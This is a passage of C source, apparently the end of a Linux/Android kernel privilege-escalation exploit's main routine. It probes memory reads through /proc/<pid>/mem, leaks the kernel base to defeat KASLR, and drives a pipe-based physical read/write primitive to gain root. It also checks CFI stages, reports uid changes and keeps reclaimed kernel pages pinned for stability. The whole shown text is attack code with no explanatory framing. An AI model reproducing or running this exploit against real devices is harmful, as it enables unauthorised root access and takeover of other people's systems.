            mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (m != MAP_FAILED) {
          snprintf(m, 4096, "child-secret-%d", (int)getpid());
        }
        uint64_t info[2] = {(uint64_t)(uintptr_t)m, (uint64_t)getpid()};
        ssize_t w0 = write(pp[1], info, sizeof(info));
        (void)w0;
        close(pp[1]);
        char sink;
        ssize_t r = read(pp[0], &sink, 1);
        (void)r;
        close(pp[0]);
        _exit(0);
      }
      uint64_t info[2] = {0, 0};
      ssize_t g = read(pp[0], info, sizeof(info));
      char out[64];
      memset(out, 0, sizeof(out));
      if (g == (ssize_t)sizeof(info) && info[0]) {
        /* channel 1: /proc/<pid>/mem */
        char path[64];
        snprintf(path, sizeof(path), "/proc/%d/mem", (int)c);
        int mf = open(path, O_RDONLY);
        int e_open = errno;
        ssize_t n = -1;
        int e_read = 0;
        if (mf >= 0) {
          errno = 0;
          n = pread(mf, out, sizeof(out) - 1, (off_t)info[0]);
          e_read = errno;
          close(mf);
        }
        pr_info("vmreadv: proc-mem open_errno=%d read=%zd errno=%d data=\"%.24s\"\n",
                e_open, n, e_read, out);
      }
      ssize_t w = write(pp[1], "x", 1);
      (void)w;
      close(pp[1]);
      close(pp[0]);
      int st = 0;
      waitpid(c, &st, 0);
    }
  }

  log_startup_context();
  init_ashmem_path();

  pin_to_core(CORE);
  if (!slide_leak_kernel_base()) {
    pr_error("slide kaslr leak failed\n");
    return 1;
  }
  if (getenv("SLIDE_ONLY")) {
    pr_success("slide-only done base=%016zx slide=%016zx p0_offset=%08zx\n", kaslr_base,
               kaslr_slide, slide_p0_offset);
    return 0;
  }

  pin_to_core(CORE);

  run_main_route_threads();

  pr_success(
      "pipe-physrw-summary pid=%d done=%d root=%d kaslr=%d base=%016zx slide=%016zx\n",
      getpid(), atomic_load(&cfi_stage_done), root_child_done, kaslr_done, kaslr_base,
      kaslr_slide);
  pr_success("pipe physrw pid=%d done=%d root=%d kaslr=%d uid=%u->%u\n", getpid(),
             atomic_load(&cfi_stage_done), root_child_done, kaslr_done, root_uid_before,
             root_uid_after);
  int exploit_ok = atomic_load(&cfi_stage_done) && root_child_done;
  if (exploit_ok) {
    pid_t keeper = spawn_allocation_keeper();
    pr_success("stability keeper pid=%d retaining reclaimed kernel pages\n", keeper);
  }
  if (stamp_stage_failed) {
    return 2;
  }
  if (cfi_restore_failed) {
    return 3;
  }
  return exploit_ok ? 0 : 1;
}